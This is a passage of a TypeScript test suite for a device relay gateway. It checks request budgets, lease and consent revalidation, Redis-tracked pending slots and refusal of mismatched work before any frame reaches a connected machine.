      if (!tail) await advance(x.m);
      const pending = [x.debt.pair, ...(tail ? [tail.pair] : [])];
      const check = async () => {
        const row = await machine(x.m);
        expect(row.pending_ceiling_reductions).toEqual(pending);
        expect(row.consent).toEqual((tail ?? x.debt).pair.expected);
        expect(row.program_run_id).toBe(x.socket.programRunId);
        expect((await x.cache.get(deviceLeaseKey(x.deviceId))) === lease).toBe(true);
        expect(await owed(x.m, 2)).toEqual(x.debt.row);
        if (tail) expect(await owed(x.m, 3)).toEqual(tail.row);
      };
      await check();
      await bytes(x.m, tail ? "[3,3]" : "[3,2]", x.caller);
      block.release();
      expect(await result).toBe(true);
      expect(await x.cache.hmget(x.keys.state(id), "phase", "refusal")).toEqual([
        "refused",
        "take",
      ]);
      expect(await x.cache.zcard(x.keys.pending)).toBe(0);
      expect(requests(x.socket)).toHaveLength(0);
      await check();
      await noConsumers();
    } finally {
      await child.close();
    }
  },
);

it.each([10001, 0, 123.5])("refuses a T08 budget of %s before reserving state", async (budget) => {
  const x = await setup();
  const c = await x.capture();
  const id = c.gateway.requestId();
  expect(isDeviceRequestNotSent(await transmit(c, budget))).toBe(true);
  expect(
    await x.cache.exists(x.keys.list, x.keys.pending, x.keys.state(id), x.keys.result(id)),
  ).toBe(0);
  expect(requests(x.socket)).toEqual([]);
  c.dispose();
});

it("keeps the shortened T08 budget through final revalidation after the answer", async () => {
  const x = await setup();
  const c = await x.capture();
  const id = c.gateway.requestId();
  const sent = transmit(c, 2000);
  const request = await waitFor(async () => requests(x.socket)[0]);
  expect(request.deadlineMs).toBe(2000);
  const final = barrier(b, "sample", true);
  reply(x.socket, id, { ok: true, result: x.debt.pair.expected });
  await final.hit;
  expect(await x.cache.hget(x.keys.state(id), "phase")).toBe("answered");
  await waitFor(async () => {
    const [s, us] = await x.cache.time();
    return Number(s) * 1000 + Math.floor(Number(us) / 1000) >= c.gateway.queuedAt + 2000;
  });
  expect(c.signal.aborted).toBe(false);
  final.release();
  expect(await sent).toSatisfy(isSandboxOperationOutcomeUnknownError);
  expect(await x.cache.llen(x.keys.list)).toBe(0);
  expect(await x.cache.zcard(x.keys.pending)).toBe(0);
  expect(requests(x.socket)).toHaveLength(1);
  await unchanged(x);
  c.dispose();
});

it("retires opt-in on an already connected socket without expiring ordinary capability", async () => {
  const x = await setup();
  const c = await x.capture();
  const key = deviceTransportKey(
    x.deviceId,
    required(await x.cache.get(deviceLeaseKey(x.deviceId))),
  );
  const { isolatedV1, ...plain } = JSON.parse(required(await x.cache.get(key)));
  expect(isolatedV1).toBe(true);
  const ttl = await x.cache.pttl(key);
  await x.holder.dispose();
  expect(JSON.parse(required(await x.cache.get(key)))).toEqual(plain);
  expect(await x.cache.pttl(key)).toBeGreaterThan(0);
  expect(await x.cache.pttl(key)).toBeLessThanOrEqual(ttl);
  await expect(x.capture()).rejects.toThrow();
  await expect(scoped(c.check)).rejects.toThrow();
  expect(await b.app.get(DialInRelay).online(x.deviceId)).toBe(true);
  c.dispose();
});

async function controlBarrier(x: Awaited<ReturnType<typeof setup>>, socket = x.socket) {
  const count = requests(socket).length;
  const body = { op: "lowerCeiling", args: x.debt.pair.lower };
  const sent = scoped(() =>
    b.app.get(DialInRelay).request(x.deviceId, body, {
      timeoutMs: 10000,
      expectedConnectionId: socket.ready.connectionId,
    }),
  );
  const req = await Promise.race([
    waitFor(async () => requests(socket)[count]),
    sent.then(() => {
      throw Error("Control completed before a socket reply");
    }),
  ]);
  expect(req.body).toEqual(body);
  reply(socket, req.id, x.debt.pair.expected);
  expect(await sent).toEqual(x.debt.pair.expected);
  return req.id;
}

it.each(["generation", "cancel", "expire", "lease", "program"])(
  "rechecks after the first credential check on %s change",
  async (kind) => {
    const x = await setup();
    const timeout = kind === "expire" ? 2000 : 10000;
    const c = await x.capture(timeout),
      key = x.keys.state(c.gateway.requestId());
    const machines = a.app.get(DialInMachines);
    const actual = machines.dispatchGeneration.bind(machines);
    const checked = gate(),
      go = gate();
    releases.add(go.open);
    const guard = vi
      .spyOn(machines, "dispatchGeneration")
      .mockImplementationOnce(async (...args) => {
        const generation = await actual(...args);
        if (generation !== c.dispatchGeneration) throw Error("First check did not match");
        checked.open();
        await go.promise;
        return generation;
      });
    const sent = transmit(c, timeout);
    await checked.promise;
    expect(await x.cache.hget(key, "phase")).toBe("claimed");
    if (kind === "generation") await advance(x.m);
    if (kind === "cancel") c.dispose();
    const oldPublication = deviceTransportKey(
      x.deviceId,
      required(await x.cache.get(deviceLeaseKey(x.deviceId))),
    );
    if (kind === "lease") await x.cache.del(deviceLeaseKey(x.deviceId));
    const next = kind === "program" || kind === "lease" ? await connect(b, x.m) : x.socket;
    if (kind === "expire") await waitFor(async () => c.signal.aborted);
    go.open();
    expect(isDeviceRequestNotSent(await sent)).toBe(true);
    guard.mockRestore();
    expect(requests(x.socket)).toHaveLength(0);
    expect(requests(next)).toHaveLength(0);
    if (kind === "lease") {
      // Removing the key bypasses the takeover notice. The old subscriber can still pop
      // ordinary work until renewal fails. Only disconnect it after proving isolated refusal.
      if (x.socket.ws.readyState !== WebSocket.CLOSED) await closeSocket(x.socket);
      await waitFor(async () => (await x.cache.exists(oldPublication)) === 0);
      expect(x.socket.ws.readyState).toBe(WebSocket.CLOSED);
    }
    const control = await controlBarrier(x, next);
    expect(requests(next).map((f) => f.id)).toEqual([control]);
    if (next !== x.socket) expect(requests(x.socket)).toEqual([]);
    expect(await x.cache.hget(key, "phase")).toBe("refused");
    await unchanged(x, next);
    c.dispose();
  },
);

it("does not treat an old id or a bus notification as a newer reply", async () => {
  const x = await setup();
  const first = await x.capture(),
    sent = transmit(first);
  const old = await waitFor(async () => requests(x.socket)[0]);
  first.dispose();
  expect(await sent).toSatisfy(isSandboxOperationOutcomeUnknownError);
  const second = await x.capture(),
    next = transmit(second);
  const fresh = await waitFor(async () => requests(x.socket)[1]);
  expect(fresh.id).not.toBe(old.id);
  const body = { ok: true, result: x.debt.pair.expected };
  await completedReply(x.socket, old.id, body);
  const bus = b.app.get<import("@capybara-hq/plugin-sdk").ExtensionContext["bus"]>(KERNEL_BUS);
  await bus.publish(deviceResTopic(fresh.id), { type: "res", id: fresh.id, body: { ok: false } });
  await controlBarrier(x);
  await unanswered(x, old.id);
  await unanswered(x, fresh.id);
  await completedReply(x.socket, fresh.id, body);
  expect(await next).toEqual({ type: "res", id: fresh.id, body });
  expect(await x.cache.hget(x.keys.state(fresh.id), "phase")).toBe("answered");
  expect(await x.cache.exists(deviceResKey(fresh.id))).toBe(0);
  await unanswered(x, old.id);
  second.dispose();
  await unchanged(x);
});

it("refuses if the lease disappears after sampling and before the scoped read", async () => {
  const x = await setup();
  const block = barrier(b, "sample", true);
  const pending = x.capture().then(
    (c) => {
      c.dispose();
      return true;
    },
    () => false,
  );
  await block.hit;
  await x.cache.del(deviceLeaseKey(x.deviceId));
  block.release();
  expect(await pending).toBe(false);
  expect(await x.cache.exists(x.keys.list, x.keys.pending)).toBe(0);
});

it("never admits replacement publication fields for an existing route", async () => {
  const x = await setup();
  const token = required(await x.cache.get(deviceLeaseKey(x.deviceId)));
  const key = deviceTransportKey(x.deviceId, token);
  const publication = required(await x.cache.get(key));
  for (const change of [
    { machineId: randomUUID() },
    { connectionId: randomUUID() },
    { programRunId: randomUUID() },
    { maxFrameBytes: 32768 },
  ]) {
    const c = await x.capture();
    await x.cache.set(key, JSON.stringify({ ...JSON.parse(publication), ...change }), "KEEPTTL");
    await expect(scoped(c.check)).rejects.toThrow();
    expect(isDeviceRequestNotSent(await transmit(c))).toBe(true);
    expect(await x.cache.exists(x.keys.state(c.gateway.requestId()))).toBe(0);
    await x.cache.set(key, publication, "KEEPTTL");
    c.dispose();
  }
});

it("rejects capture inside a transaction before waiting on Redis", async () => {
  const x = await setup();
  const time = vi.spyOn(b.app.get(DialInGateway).redis, "time");
  try {
    await expect(scoped(() => b.app.get(TransactionHost).run(() => x.capture()))).rejects.toThrow();
    expect(time).not.toHaveBeenCalled();
  } finally {
    time.mockRestore();
  }
});

// 5.1b T13: ordinary device work, built on the host, through the real child and the
// authenticated socket. The child only relays the prepared step's projection.
async function workSetup() {
  retention = true;
  // A stream opens only on the replica holding the socket; it never moves to another.
  const local = (await install(a)).caller;
  const caller = (await install(b)).caller;
  const m = await enroll();
  const socket = await connect(a, m);
  const deviceId = m.who.deviceId;
  // an exec or background start states its own request, as the facade does (`once-approval.ts`)
  const capture = (ms = 10000, work?: ExpectedWork) =>
    scoped(() => caller.capture(deviceId, "work", ms, undefined, work));
  const captureLocal = (ms = 10000) => scoped(() => local.capture(deviceId, "work", ms));
  return {
    m,
    socket,
    deviceId,
    capture,
    captureLocal,
    caller,
    local,
    cache: a.app.get(DialInGateway).redis,
  };
}
const workRules = { writeRoots: ["/w"], privateHosts: [], publicNetwork: "open" } as const;
async function instanceStatus(deviceId: string, status: "creating" | "running" | "suspended") {
  await db
    .updateTable("device_instances")
    .set({ status, ...(status === "creating" && { handle: null }) })
    .where("org_id", "=", orgId)
    .where("device_id", "=", deviceId)
    .execute();
}

it.each(["service.ensure", "service.request"] as const)(
  "closes a dispatched %s as unknown when its reply races tree cleanup",
  async (op) => {
    const x = await workSetup();
    const keys = isolatedKeys(x.deviceId, x.socket.ready.connectionId);
    const name = "local-agents.agents";
    const probe = { op: "service.ensure", rules: seamRules, spec: { name }, ifRunning: true };
    const body = op === "service.ensure" ? probe : { op, name, body: "aGk=", timeoutMs: 5000 };
    const send = async () => {
      const c = await x.capture(60_000);
      releases.add(c.dispose);
      const id = c.gateway.requestId();
      const frame = { type: "req", id, deadlineMs: 60_000, body };
      return { id, sent: transmit(c, frame.deadlineMs, { frame }) };
    };
    const answer = {
      ok: true,
      result: op === "service.ensure" ? seamStatus(name) : { body: "b2s=" },
    };
    const first = await send();
    await waitFor(async () => requests(x.socket).find((r) => r.id === first.id));
    expect(requests(x.socket)[0]?.body).toEqual(body);
    const tree = await oweTree(x.m, "tree_ended");
    await tree.check();
    const state = keys.state(first.id);
    const charge = await x.cache.zscore(keys.pending, first.id);
    expect(charge).not.toBeNull();
    const notify = vi.spyOn(x.socket.gateway.bus, "publish");
    // Lose the wake on one path. The result poll must also see the terminal state.
    if (op === "service.request") notify.mockResolvedValueOnce(undefined);
    await completedReply(x.socket, first.id, answer);
    expect(await x.cache.hmget(state, "phase", "closed")).toEqual(["may-have-sent", "1"]);
    expect(notify).toHaveBeenCalledWith(deviceResTopic(first.id), { id: first.id });
    let outcome: unknown;
    void first.sent.then((value) => {
      outcome = value;
    });
    await waitFor(async () => outcome);
    expect(outcome).toSatisfy(isSandboxOperationOutcomeUnknownError);
    expect(isDeviceRequestNotSent(outcome)).toBe(false);
    await completedReply(x.socket, first.id, answer);
    expect(await x.cache.exists(keys.result(first.id))).toBe(0);
    expect(await x.cache.zscore(keys.pending, first.id)).toBe(charge);
    // A new call during the same drain is refused *before* reservation.
    expect(await (await send()).sent).toSatisfy(isDeviceRequestNotSent);
    expect(requests(x.socket)).toHaveLength(1);

    const original = await tree.read();
    const done = scoped(() => grantWorker().process(original.data as GrantJob));
    const stop = await waitFor(async () => requests(x.socket)[1]);
    expect(stop.body).toEqual({ op: "stopTree", args: tree.target });
    reply(x.socket, stop.id, tree.target);
    await done;
    await tree.check(true);
    // Only a subsequent, admissible late answer may free the original slot.
    await completedReply(x.socket, first.id, answer);
    expect(await x.cache.zscore(keys.pending, first.id)).toBeNull();
    expect(await x.cache.exists(keys.result(first.id))).toBe(0);
    const fresh = await send();
    await waitFor(async () => requests(x.socket).find((r) => r.id === fresh.id));
    await completedReply(x.socket, fresh.id, answer);
    expect(await fresh.sent).toEqual({ type: "res", id: fresh.id, body: answer });
    await advance(x.m);
    await completedReply(x.socket, fresh.id, { ok: false });
    expect(await x.cache.hmget(keys.state(fresh.id), "phase", "closed")).toEqual([
      "answered",
      null,
    ]);
    expect(JSON.parse(required(await x.cache.get(keys.result(fresh.id)))).body).toEqual(answer);
    expect(requests(x.socket).map((r) => r.id)).toEqual([first.id, stop.id, fresh.id]);
  },
);

it("binds a long service capture to its host timeout and refuses insufficient budgets before send", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const h = { id: x.deviceId };
    const owner = {
      kind: "account",
      accountId: x.m.who.accountId,
      conversationId: randomUUID(),
    } as const;
    const launch = { op: "service.ensure", name: "demo.echo" } as const;
    const forLaunch = (ms: number) =>
      scoped(() => x.caller.capture(x.deviceId, "work", ms, undefined, launch));
    await expect(forLaunch(90_001)).rejects.toThrow();
    const beforeLaunch = requests(x.socket).length;
    for (const spec of [seamSpec(launch.name), { ...seamSpec("demo.other"), host: true }]) {
      const rules = seamRules;
      const placement =
        "host" in spec && spec.host ? { placementId: randomUUID(), generation: 1 } : undefined;
      const call = { method: "ensureService", args: { h, spec, rules, placement } } as never;
      await expect(child.work(await forLaunch(90_000), call, owner, 90_000)).rejects.toThrow();
    }
    expect(requests(x.socket)).toHaveLength(beforeLaunch);
    // A service lease cannot be borrowed by another op, used without a binding, or changed.
    const service = { op: "service.request", timeoutMs: 90_000 } as const;
    const captureService = (ms: number, timeoutMs: number = service.timeoutMs) =>
      scoped(() => x.caller.capture(x.deviceId, "work", ms, undefined, { ...service, timeoutMs }));
    await expect(captureService(150_001)).rejects.toThrow();
    const beforeService = requests(x.socket).length;
    const ask = {
      method: "serviceRequest",
      args: { h, name: "demo.echo", body: new Uint8Array([1]), timeoutMs: 80_000 },
    } as never;
    await expect(child.work(await captureService(150_000), ask, owner, 150_000)).rejects.toThrow();
    await expect(child.work(await x.capture(150_000), ask, owner, 150_000)).rejects.toThrow();
    await expect(
      child.work(
        await captureService(150_000),
        { method: "stat", args: { h, path: "/w/a.txt", rules: workRules } } as never,
        owner,
        150_000,
      ),
    ).rejects.toThrow();
    // Refuse both at preparation and after lane time has reduced an exact fit.
    for (const ms of [60_000, 110_000])
      await expect(
        child.work(await captureService(ms, 80_000), ask, owner, ms),
      ).rejects.toMatchObject({
        code: "invalid_request",
        message:
          "The device service request cannot fit the remaining time. Retry with a shorter timeout.",
      });
    expect(requests(x.socket)).toHaveLength(beforeService);
  } finally {
    await child.close();
  }
});

// PR2b: an exec may outlast a unary request, to its command's own timeout; a change of its
// authority while it runs ends it then, never at the command's deadline.
it("lets an exec outlast a unary request, and ends it when its authority goes", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const h = { id: x.deviceId };
    const actor = { accountId: x.m.who.accountId, conversationId: randomUUID(), runId: "run8" };
    const owner = {
      kind: "account",
      accountId: actor.accountId,
      conversationId: actor.conversationId,
    } as const;
    const timeoutMs = 600_000;
    const req = {
      command: "sleep 3600",
      cwd: "/w",
      env: {},
      timeoutMs,
      maxOutputBytes: 4096,
      tag: "01d1a949-e568-7000-8000-000000000008",
      actor,
      rules: workRules,
      authoritySource: "auto",
    };
    // the command's bound and the answer margin (30 s here), past one unary request
    const budget = timeoutMs + 40_000;
    // Unbound work refuses a capture longer than a unary request, before any frame.
    const stat = { method: "stat", args: { h, path: "/w/a.txt", rules: workRules } } as never;
    const before = requests(x.socket).length;
    const refusedStat = await child.work(await x.capture(budget), stat, owner, budget).then(
      () => undefined,
      (error: unknown) => error,
    );
    expect(refusedStat).toBeDefined();
    expect(requests(x.socket)).toHaveLength(before);
    // the exec is sent with its whole bound
    const c = await x.capture(budget, expectedWork("exec", req));
    let settled: { ok: boolean; error?: unknown } | undefined;
    const sent = child.work(c, { method: "exec", args: { h, req } } as never, owner, budget).then(
      () => {
        settled = { ok: true };
      },
      (error: unknown) => {
        settled = { ok: false, error };
      },
    );
    const frame = await waitFor(async () => {
      if (settled) throw Error(`No exec frame: ${String(settled.error)}`);
      return requests(x.socket)[before];
    });
    if (frame.type !== "req") throw Error("Expected a request");
    expect(frame.body).toMatchObject({ op: "exec", args: { timeoutMs } });
    expect(frame.deadlineMs).toBeGreaterThan(ISOLATED_UNARY_DEADLINE_MS);
    // the instance is abandoned: the isolated call's own checks end the wait (the frame may have
    // reached the machine, so its outcome is unknown)
    const abandon = (at: Date | null) =>
      db
        .updateTable("device_instances")
        .set({ abandoned_at: at })
        .where("org_id", "=", orgId)
        .where("device_id", "=", x.deviceId)
        .execute();
    await abandon(new Date());
    try {
      const ended = await waitFor(async () => settled, 15_000, "the long exec ends");
      expect(ended.ok).toBe(false);
      await sent;
    } finally {
      await abandon(null);
    }
  } finally {
    await child.close();
  }
});

// T15: an abandoned exec's outstanding slot is freed once the device confirms its end, and an
// owed stop is never refused for want of a slot.
async function abandonedExec(
  x: Awaited<ReturnType<typeof workSetup>>,
  child: Awaited<ReturnType<typeof childRevision>>,
  tag: string,
) {
  const accountId = x.m.who.accountId;
  const conversationId = randomUUID();
  const req = {
    command: "sleep 3600",
    cwd: "/w",
    env: {},
    timeoutMs: 600_000,
    maxOutputBytes: 4096,
    tag,
    actor: { accountId, conversationId, runId: "run15" },
    rules: workRules,
    authoritySource: "auto",
  };
  const budget = 640_000;
  const c = await x.capture(budget, expectedWork("exec", req));
  const before = requests(x.socket).length;
  const owner = { kind: "account", accountId, conversationId } as const;
  const call = { method: "exec", args: { h: { id: x.deviceId }, req } } as never;
  const sent = child.work(c, call, owner, budget).then(
    () => undefined,
    (error: unknown) => error,
  );
  const frame = await waitFor(async () => requests(x.socket)[before]);
  c.dispose();
  expect(await sent).toBeDefined();
  const keys = isolatedKeys(x.deviceId, x.socket.ready.connectionId);
  await waitFor(async () => (await x.cache.hexists(keys.state(frame.id), "closed")) === 1);
  // abandoned, the slot is still charged until the original deadline
  expect(Number(await x.cache.zscore(keys.pending, frame.id))).toBeGreaterThan(
    Date.now() + 500_000,
  );
  return { id: frame.id, keys };
}

async function killOn(
  x: Awaited<ReturnType<typeof workSetup>>,
  child: Awaited<ReturnType<typeof childRevision>>,
  tags: string[],
  result: { killed: string[]; stopped: string[] },
) {
  const c = await x.capture(10000);
  const before = requests(x.socket).length;
  const call = { method: "kill", args: { h: { id: x.deviceId }, tags } } as never;
  const sent = child.work(c, call, { kind: "worker" }, 10000).catch((e: unknown) => e);
  const frame = await waitFor(async () => requests(x.socket)[before]);
  expect(frame.body).toStrictEqual({ op: "kill", args: { tags } });
  await completedReply(x.socket, frame.id, { ok: true, result });
  await sent;
  c.dispose();
}

it("frees an abandoned exec's slot when the device answers it late, answering nobody", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const { id, keys } = await abandonedExec(x, child, "01d1a949-e568-7000-8000-000000000015");
    await completedReply(x.socket, id, {
      ok: true,
      result: { exitCode: 0, timedOut: false, stdout: "", stderr: "", truncated: false },
    });
    expect(await x.cache.zscore(keys.pending, id)).toBeNull();
    expect(await x.cache.hget(keys.state(id), "ended")).toBe("1");
    expect(await x.cache.hget(keys.state(id), "phase")).toBe("may-have-sent");
    expect(await x.cache.exists(keys.result(id))).toBe(0);
  } finally {
    await child.close();
  }
});

it("frees an abandoned exec's slot only on a kill that requested and stopped its tag", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const one = "01d1a949-e568-7000-8000-000000000151";
    const two = "01d1a949-e568-7000-8000-000000000152";
    const first = await abandonedExec(x, child, one);
    const second = await abandonedExec(x, child, two);
    const held = async (id: string) => (await x.cache.zscore(first.keys.pending, id)) !== null;
    // nothing reported stopped: both still charged
    await killOn(x, child, [one], { killed: [], stopped: [] });
    expect([await held(first.id), await held(second.id)]).toEqual([true, true]);
    // a stopped tag the kill never requested selects nothing
    await killOn(x, child, [one], { killed: [one], stopped: [one, two] });
    expect([await held(first.id), await held(second.id)]).toEqual([false, true]);
    await killOn(x, child, [two], { killed: [], stopped: [two] });
    expect(await held(second.id)).toBe(false);
    // the kills' own slots are freed by their answers
    expect(await x.cache.zcard(first.keys.pending)).toBe(0);
  } finally {
    await child.close();
  }
});

it("admits an owed stop past a lane full of ordinary work, within its own headroom", async () => {
  const x = await workSetup();
  const child = await childRevision();
  const keys = isolatedKeys(x.deviceId, x.socket.ready.connectionId);
  const fill = async (n: number) => {
    const at = Date.now() + 600_000;
    for (let i = 0; i < n; i++) await x.cache.zadd(keys.pending, at, randomUUID());
  };
  try {
    await fill(32);
    const before = requests(x.socket).length;
    const stat = {
      method: "stat",
      args: { h: { id: x.deviceId }, path: "/w/a.txt", rules: workRules },
    } as never;
    const owner = {
      kind: "account",
      accountId: x.m.who.accountId,
      conversationId: randomUUID(),
    } as const;
    const c = await x.capture(10000);
    const refusedStat = await child.work(c, stat, owner, 10000).then(
      () => undefined,
      (error: unknown) => error,
    );
    c.dispose();
    expect(refusedStat).toBeDefined();
    expect(requests(x.socket)).toHaveLength(before);
    const tag = "01d1a949-e568-7000-8000-000000000153";
    await killOn(x, child, [tag], { killed: [], stopped: [tag] });
    // the headroom is bounded too
    await fill(40 - (await x.cache.zcard(keys.pending)));
    const k = await x.capture(10000);
    const call = { method: "kill", args: { h: { id: x.deviceId }, tags: [tag] } } as never;
    const refusedKill = await child.work(k, call, { kind: "worker" }, 10000).then(
      () => undefined,
      (error: unknown) => error,
    );
    k.dispose();
    expect(refusedKill).toBeDefined();
    expect(requests(x.socket)).toHaveLength(before + 1);
  } finally {
    await x.cache.del(keys.pending);
    await child.close();
  }
});

it("runs lifecycle, file and command work through the real child", async () => {
  await exerciseWork(await workSetup());
});

async function exerciseWork(
  x: Pick<Awaited<ReturnType<typeof workSetup>>, "m" | "socket" | "deviceId" | "capture">,
  caller?: TestKernel,
) {
  const child = await childRevision(caller ? { caller } : {});
  try {
    const h = { id: x.deviceId };
    const tree = { service: "local-agents.agents", placementId: "p7", treeId: "t7" };
    const tag = "01d1a949-e568-7000-8000-000000000007";
    const actor = { accountId: x.m.who.accountId, conversationId: randomUUID(), runId: "run7" };
    const owner = {
      kind: "account",
      accountId: actor.accountId,
      conversationId: actor.conversationId,
    } as const;
    const req = {
      command: "printf ok",
      cwd: "/w",
      env: { LANG: "C.UTF-8" },
      timeoutMs: 5000,
      maxOutputBytes: 4096,
      tag,
      actor,
      rules: workRules,
      authoritySource: "auto",
    };
    const cases: {
      call: DeviceWorkCall;
      body: unknown;
      result: unknown;
      value: unknown;
      principal?: BoundDeviceCall["principal"];
    }[] = [
      {
        call: { method: "stat", args: { h, path: "/w/a.txt", rules: workRules } } as never,
        body: { op: "stat", args: { path: "/w/a.txt", rules: workRules } },
        result: { size: 3, isDir: false },
        value: { size: 3, isDir: false },
        principal: owner,
      },
      {
        call: {
          method: "readFile",
          args: { h, path: "/w/a.txt", maxBytes: 16, rules: workRules },
        } as never,
        body: { op: "readFile", args: { path: "/w/a.txt", maxBytes: 16, rules: workRules } },
        result: { dataB64: Buffer.from("ok\n").toString("base64"), truncated: false },
        value: { data: Uint8Array.from(Buffer.from("ok\n")), truncated: false },
        principal: owner,
      },
      {
        call: {
          method: "writeFile",
          args: {
            h,
            path: "/w/b.txt",
            bytes: Uint8Array.from(Buffer.from("hi")),
            rules: workRules,
          },
        } as never,
        body: {
          op: "writeFile",
          args: {
            path: "/w/b.txt",
            dataB64: Buffer.from("hi").toString("base64"),
            rules: workRules,
          },
        },
        result: null,
        value: null,
        principal: owner,
      },
      {
        call: { method: "exec", args: { h, req } } as never,
        body: { op: "exec", args: req },
        result: { exitCode: 0, timedOut: false, stdout: "ok", stderr: "", truncated: false },
        value: { exitCode: 0, timedOut: false, stdout: "ok", stderr: "", truncated: false },
        principal: owner,
      },
      {
        call: { method: "kill", args: { h, tags: [tag] } } as never,
        body: { op: "kill", args: { tags: [tag] } },
        result: { killed: [tag], stopped: [tag] },
        value: { killed: [tag], stopped: [tag] },
        principal: { kind: "worker" },
      },
      {
        call: { method: "stopTree", args: { h, tree } } as never,
        body: { op: "stopTree", args: tree },
        result: tree,
        value: tree,
        principal: { kind: "worker" },
      },
      {
        call: { method: "suspend", args: { h } } as never,
        body: { op: "suspend", args: {} },
        result: null,
        value: null,
        principal: { kind: "worker" },
      },
    ];
    for (const item of cases) {
      if (caller && !["exec", "kill", "stopTree"].includes(item.call.method)) continue;
      // A command's answer must fit its budget: its own timeout plus the relay answer margin
      // (30 s in this configuration).
      const budget = item.call.method === "exec" ? 40000 : 10000;
      const c = await x.capture(
        budget,
        isWorkOp(item.body) ? expectedWork(item.body.op, item.body.args) : undefined,
      );
      const before = requests(x.socket).length;
      const sent = child.work(c, item.call, item.principal, budget).then(
        (value) => ({ ok: true as const, value }),
        (error) => ({ ok: false as const, error }),
      );
      const frame = await Promise.race([
        waitFor(async () => requests(x.socket)[before]),
        sent.then((r) => {
          throw Error(`No frame for ${item.call.method}: ${r.ok ? "resolved" : String(r.error)}`);
        }),
      ]);
      if (frame.type !== "req") throw Error("Expected a request");
      expect(frame.id).toBe(c.gateway.requestId());
      expect(frame.body).toStrictEqual(item.body);
      await completedReply(x.socket, frame.id, { ok: true, result: item.result });
      expect(await sent).toStrictEqual({ ok: true, value: item.value });
      expect(requests(x.socket)).toHaveLength(before + 1);
    }
  } finally {
    await child.close();
  }
}

it("creates through the real child before the instance has a handle", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    await instanceStatus(x.deviceId, "creating");
    const name = `cap-device-${x.deviceId}`;
    const limits = { cpu: 1, memoryMb: 512, diskMb: 1024, maxCommandSeconds: 30 };
    const baseline = { ...workRules, writeRoots: [] };
    // A device-local file system is a record only: no machine request.
    const owner = { kind: "account", accountId: x.m.who.accountId, conversationId: null } as const;
    const fs = await child.work(
      await x.capture(),
      { method: "createFileSystem", args: { name, limits } } as never,
      owner,
    );
    expect(fs).toStrictEqual({ id: x.deviceId });
    expect(requests(x.socket)).toHaveLength(0);
    const c = await x.capture();
    const sent = child.work(
      c,
      {
        method: "create",
        args: {
          name,
          limits,
          fileSystem: { id: x.deviceId },
          rules: baseline,
          fence: { token: 1 },
        },
      } as never,
      owner,
    );
    const frame = await waitFor(async () => requests(x.socket)[0]);
    if (frame.type !== "req") throw Error("Expected a request");
    expect(frame.body).toStrictEqual({ op: "create", args: { limits, rules: baseline } });
    const roots = { workspace: "/w", skills: "/s", tmp: "/t" };
    await completedReply(x.socket, frame.id, { ok: true, result: { roots } });
    expect(await sent).toStrictEqual({ id: x.deviceId, roots });
  } finally {
    await child.close();
  }
});

it("refuses mismatched or absent work before any frame", async () => {
  const x = await workSetup();
  const child = await childRevision();
  try {
    const h = { id: x.deviceId };
    // The fixture advertises no list: the isolated point keeps it absent.
    expect(child.point.list).toBeUndefined();
    // The instance is suspended: only its lifecycle and stops may target it.
    await instanceStatus(x.deviceId, "suspended");
    const owner = { kind: "account", accountId: x.m.who.accountId, conversationId: null } as const;
    await expect(
      child.work(
        await x.capture(),
        { method: "stat", args: { h, path: "/w/a.txt", rules: workRules } } as never,
        owner,
      ),
    ).rejects.toThrow();
    // A handle for another instance never reaches the broker.
    await instanceStatus(x.deviceId, "running");
    await expect(
      child.work(await x.capture(), {
        method: "suspend",
        args: { h: { id: randomUUID() } },
      } as never),
    ).rejects.toThrow();
    expect(requests(x.socket)).toHaveLength(0);
    expect(await x.cache.exists(isolatedKeys(x.deviceId, x.socket.ready.connectionId).list)).toBe(
      0,
    );
  } finally {
    await child.close();
  }
});

it.each(["epoch", "revision", "revocation"] as const)(
  "refuses a work item whose machine %s changes between take and write",
  async (change) => {
    const x = await workSetup();
    const child = await childRevision();
    try {
      const owner = {
        kind: "account",
        accountId: x.m.who.accountId,
        conversationId: null,
      } as const;
      const block = barrier(a, "take");
      const c = await x.capture();
      const sent = child
        .work(
          c,
          {
            method: "stat",
            args: { h: { id: x.deviceId }, path: "/w/a.txt", rules: workRules },
          } as never,
          owner,
        )
        .then(
          () => undefined,
          (error: unknown) => error,
        );
      await block.hit;
      const machines = db
        .updateTable("device_machines")
        .where("org_id", "=", orgId)
        .where("id", "=", x.m.machineId);
      if (change === "epoch")
        await machines
          .set({ consent: sql`jsonb_set(consent, '{epoch}', to_jsonb(${randomUUID()}::text))` })
          .execute();
      if (change === "revision") await advance(x.m);
      if (change === "revocation") await machines.set({ revoked_at: new Date() }).execute();
      block.release();
      const outcome = await sent;
      expect(isDeviceRequestNotSent(outcome)).toBe(true);
      expect(requests(x.socket)).toEqual([]);
    } finally {
      await child.close();
    }
  },
);

it.each(["accountId", "orgId", "deviceId"] as const)(
  "refuses a service admission naming another %s before it is queued",
  async (field) => {
    const x = await workSetup();
    const c = await x.capture();
    const g = c.gateway;
    const admission = {
      service: "local-agents.agents",
      placementId: "p7",
      treeId: "t7",
      orgId: g.orgId,
      accountId: g.accountId,
      deviceId: g.deviceId,
      conversationId: randomUUID(),
      initiator: "agent",
      root: "/workspace",
      cwd: "/workspace",
      agent: "codex",
      mode: "read-only",
      modeDigest: "1f02e8ecd58f89c06ff6ebac4885947bbace17e3da81851df5bd9d9df23b097e",
      action: { kind: "launch", messageId: "m7" },
      [field]: randomUUID(),
    };
    const body = {
      op: "service.request",
      name: "local-agents.agents",
      body: "aGk=",
      timeoutMs: 5000,
      admission,
    };
    const outcome = await scoped(() =>
      g.send(
        JSON.stringify({
          deviceId: g.deviceId,
          expectedConnectionId: g.connectionId,
          maxFrameBytes: g.maxFrameBytes,
          frame: { type: "req", id: g.requestId(), deadlineMs: 10000, body },
        }),
        c.signal,
      ),
    ).catch((error: unknown) => error);
    expect(isDeviceRequestNotSent(outcome)).toBe(true);
    expect(requests(x.socket)).toEqual([]);
    c.dispose();
  },
);

it.each(["exec", "backgroundStart"] as const)(
  "refuses the %s frame of another account before it is queued",
  async (op) => {
    const x = await workSetup();
    const c = await x.capture();
    const g = c.gateway;
    const body = {
      op,
      args: {
        command: "printf ok",
        cwd: "/w",
        env: {},
        timeoutMs: 5000,
        maxOutputBytes: 4096,
        tag: "01d1a949-e568-7000-8000-000000000007",
        actor: { accountId: randomUUID(), conversationId: randomUUID() },
        rules: workRules,
